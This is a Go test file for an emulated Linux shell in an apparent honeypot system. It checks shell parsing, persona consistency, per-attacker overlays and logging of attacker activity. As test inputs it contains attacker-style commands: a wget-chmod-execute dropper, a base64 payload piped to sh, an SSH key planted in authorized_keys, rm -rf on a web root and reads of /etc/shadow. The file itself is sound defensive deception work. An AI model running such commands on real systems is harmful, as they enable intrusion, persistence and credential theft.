package tcp

import (
	"honeypot-orchestrator/backend/internal/services"
	"strings"
	"testing"
)

func newTestShell(t *testing.T, user string) (*LinuxShell, *[]map[string]interface{}) {
	t.Helper()
	t.Setenv("HONEYPOT_PAYLOAD_FETCH", "false")
	t.Setenv("HONEYPOT_PAYLOAD_DIR", t.TempDir())
	p := newLinuxPersona("web-01")
	sh := NewLinuxShell(p, newVFS(linuxBaseFS(p)), user, "203.0.113.9", 40000)
	var events []map[string]interface{}
	sh.LogEvent = func(et string, f map[string]interface{}) {
		f["event_type"] = et
		events = append(events, f)
	}
	sh.CommandEvent = "ssh_command"
	return sh, &events
}

func run(sh *LinuxShell, line string) string { return string(sh.Run(line)) }

func TestShellPromptAndCd(t *testing.T) {
	sh, _ := newTestShell(t, "root")
	if got := sh.Prompt(); got != "root@web-01:~# " {
		t.Fatalf("prompt %q", got)
	}
	if out := run(sh, "cd /tmp && pwd"); out != "/tmp\n" {
		t.Fatalf("cd && pwd: %q", out)
	}
	if out := run(sh, "cd /nope && echo reached"); !strings.Contains(out, "No such file or directory") || strings.Contains(out, "reached") {
		t.Fatalf("failed cd must stop &&: %q", out)
	}
	if out := run(sh, "cd /nope || echo fallback"); !strings.HasSuffix(out, "fallback\n") {
		t.Fatalf("||: %q", out)
	}
	if sh.Prompt() != "root@web-01:/tmp# " {
		t.Fatalf("prompt after cd %q", sh.Prompt())
	}
}

func TestShellDropperChain(t *testing.T) {
	sh, events := newTestShell(t, "root")
	out := run(sh, "cd /tmp && wget http://203.0.113.5/x.sh; chmod +x x.sh; ./x.sh")
	if !strings.Contains(out, "‘x.sh’ saved") {
		t.Fatalf("wget output: %q", out)
	}
	if n, ok := sh.FS.Stat("/tmp/x.sh"); !ok || n.mode&0111 == 0 {
		t.Fatalf("x.sh missing or not executable: %+v %v", n, ok)
	}
	var dl bool
	for _, e := range *events {
		if e["event_type"] == "download_attempt" && e["download_url"] == "http://203.0.113.5/x.sh" {
			dl = true
		}
	}
	if !dl {
		t.Fatalf("download not logged: %v", *events)
	}
	if strings.Contains(sh.Prompt(), "wget") {
		t.Fatalf("prompt polluted: %q", sh.Prompt())
	}
}

func TestShellRedirectsAndPipes(t *testing.T) {
	sh, _ := newTestShell(t, "root")
	run(sh, `echo "ssh-rsa AAAA key" >> ~/.ssh/authorized_keys`)
	if out := run(sh, "cat /root/.ssh/authorized_keys"); out != "ssh-rsa AAAA key\n" {
		t.Fatalf("append: %q", out)
	}
	if out := run(sh, "cat /etc/passwd | grep -c bash"); out != "5\n" {
		t.Fatalf("pipe: %q", out)
	}
	if out := run(sh, "cat /nope 2>/dev/null; echo $?"); out != "1\n" {
		t.Fatalf("2>/dev/null and $?: %q", out)
	}
	if out := run(sh, "ls /nope > /tmp/o 2>&1; cat /tmp/o"); !strings.Contains(out, "cannot access '/nope'") {
		t.Fatalf("2>&1: %q", out)
	}
	if out := run(sh, "echo $(whoami)@`hostname`"); out != "root@web-01\n" {
		t.Fatalf("substitution: %q", out)
	}
	if out := run(sh, "X=1; echo ${X} '$X' \"$X\""); out != "1 $X 1\n" {
		t.Fatalf("quoting: %q", out)
	}
}

func TestShellBase64PipeToShIsLogged(t *testing.T) {
	sh, events := newTestShell(t, "root")
	out := run(sh, "echo d2hvYW1pO2lk | base64 -d | sh")
	if out != "root\nuid=0(root) gid=0(root) groups=0(root)\n" {
		t.Fatalf("decoded run: %q", out)
	}
	var nested string
	for _, e := range *events {
		if e["mode"] == "nested" {
			nested = e["command"].(string)
		}
	}
	if nested != "whoami;id" {
		t.Fatalf("nested command not logged: %v", *events)
	}
}

func TestShellPersonaConsistency(t *testing.T) {
	sh, _ := newTestShell(t, "root")
	if out := run(sh, "uname -n; hostname; cat /etc/hostname"); out != "web-01\nweb-01\nweb-01\n" {
		t.Fatalf("hostname drift: %q", out)
	}
	if out := run(sh, "nproc; grep -c processor /proc/cpuinfo"); out != "2\n2\n" {
		t.Fatalf("cpu drift: %q", out)
	}
	if out := run(sh, "help"); !strings.Contains(out, "GNU bash, version 5.1.16") || strings.Contains(strings.ToLower(out), "supported commands") {
		t.Fatalf("help: %q", out)
	}
	if out := run(sh, "foo"); out != "foo: command not found\n" {
		t.Fatalf("unknown: %q", out)
	}
	if out := run(sh, "echo 'unterminated"); !strings.Contains(out, "unexpected EOF") {
		t.Fatalf("unterminated: %q", out)
	}
	if out := run(sh, "ls && "); !strings.Contains(out, "syntax error") {
		t.Fatalf("syntax: %q", out)
	}
}

func TestShellNonRootPermissions(t *testing.T) {
	sh, _ := newTestShell(t, "admin")
	if sh.Cwd != "/home/admin" {
		t.Fatalf("home %q", sh.Cwd)
	}
	if out := run(sh, "cat /etc/shadow"); out != "cat: /etc/shadow: Permission denied\n" {
		t.Fatalf("shadow: %q", out)
	}
	if out := run(sh, "sudo cat /etc/shadow | head -1"); !strings.HasPrefix(out, "root:$6$") {
		t.Fatalf("sudo: %q", out)
	}
	if out := run(sh, "id"); !strings.Contains(out, "uid=1000(admin)") {
		t.Fatalf("id: %q", out)
	}
}

func TestShellOverlayIsPerAttackerAndBounded(t *testing.T) {
	p := newLinuxPersona("web-01")
	ov := newVFSOverlays(linuxBaseFS(p), 2)
	a := NewLinuxShell(p, ov.get("198.51.100.1"), "root", "198.51.100.1", 1)
	a.Run("echo mine > /tmp/marker; rm -rf /var/www")
	again := NewLinuxShell(p, ov.get("198.51.100.1"), "root", "198.51.100.1", 2)
	if out := run(again, "cat /tmp/marker; ls /var"); !strings.Contains(out, "mine") || strings.Contains(out, "www") {
		t.Fatalf("overlay did not persist across sessions: %q", out)
	}
	other := NewLinuxShell(p, ov.get("198.51.100.2"), "root", "198.51.100.2", 1)
	if out := run(other, "cat /tmp/marker; ls /var"); !strings.Contains(out, "No such file") || !strings.Contains(out, "www") {
		t.Fatalf("overlay leaked between attackers: %q", out)
	}
	big := strings.Repeat("A", 1<<20)
	fs := ov.get("198.51.100.3")
	for i := 0; i < 5; i++ {
		_ = fs.WriteFile("/tmp/f"+string(rune('a'+i)), []byte(big), false, "root")
	}
	if err := fs.WriteFile("/tmp/g", []byte(big), false, "root"); err != errVFSFull {
		t.Fatalf("overlay quota not enforced: %v", err)
	}
	if _, ok := ov.byIP["198.51.100.1"]; ok {
		t.Fatalf("oldest overlay not evicted")
	}
}

func TestShellRunawayIsBounded(t *testing.T) {
	sh, _ := newTestShell(t, "root")
	run(sh, "echo 'sh /tmp/a' > /tmp/a")
	out := run(sh, "sh /tmp/a")
	if len(out) > 4096 {
		t.Fatalf("recursion produced %d bytes", len(out))
	}
	line := strings.Repeat("true;", 5000)
	run(sh, line)
	if sh.budget > shMaxCommands+1 {
		t.Fatalf("budget %d", sh.budget)
	}
}

func TestShellExitStatus(t *testing.T) {
	sh, _ := newTestShell(t, "root")
	if out := run(sh, "echo a; exit 3; echo never"); out != "a\n" || sh.Status != 3 || !sh.Exited {
		t.Fatalf("non-interactive exit: %q status=%d", out, sh.Status)
	}
	sh2, _ := newTestShell(t, "root")
	sh2.Interactive = true
	if out := run(sh2, "exit"); out != "logout\n" {
		t.Fatalf("interactive exit: %q", out)
	}
}

func TestShellOutputOrderAndSubstitutionStderr(t *testing.T) {
	sh, _ := newTestShell(t, "root")
	if out := run(sh, "echo first; cat /nope; echo last"); out != "first\ncat: /nope: No such file or directory\nlast\n" {
		t.Fatalf("order: %q", out)
	}
	if out := run(sh, `X="$(cat /nope)"; echo "[$X]"`); out != "cat: /nope: No such file or directory\n[]\n" {
		t.Fatalf("substitution stderr: %q", out)
	}
	o, e := sh.RunSplit("echo out; ls /nope")
	if string(o) != "out\n" || !strings.Contains(string(e), "cannot access") {
		t.Fatalf("split: %q %q", o, e)
	}
}

func TestShellBreadcrumbs(t *testing.T) {
	services.SetCredentials(services.NewCredentialPolicy("test-seed", true, services.DefaultWeakCredentials))
	sh, events := newTestShell(t, "root")
	deploy, _ := services.Credentials().Breadcrumb("deploy")
	if out := run(sh, "cat ~/.bash_history | grep sshpass"); !strings.Contains(out, deploy.Password) {
		t.Fatalf("history lacks bait: %q", out)
	}
	run(sh, "cat ~/.bash_history; grep DB_ /var/www/html/.env")
	reads := 0
	for _, e := range *events {
		if e["event_type"] == "breadcrumb_read" {
			reads++
		}
	}
	if reads != 2 {
		t.Fatalf("want one read event per bait file, got %d: %v", reads, *events)
	}
}

func TestShellBaitAccountIdentity(t *testing.T) {
	sh, _ := newTestShell(t, "deploy")
	if out := run(sh, "id; pwd; grep ^deploy: /etc/passwd | cut -d: -f6"); out != "uid=1001(deploy) gid=1001(deploy) groups=1001(deploy)\n/home/deploy\n/home/deploy\n" {
		t.Fatalf("deploy identity: %q", out)
	}
}

func TestSttyAndTty(t *testing.T) {
	sh, _ := newTestShell(t, "deploy")
	if got := run(sh, "stty size"); !strings.Contains(got, "Inappropriate ioctl") {
		t.Fatalf("non-interactive stty: %q", got)
	}
	sh.Interactive = true
	if got := run(sh, "stty size; tty; which stty"); got != "24 80\n/dev/pts/0\n/usr/bin/stty\n" {
		t.Fatalf("got %q", got)
	}
}
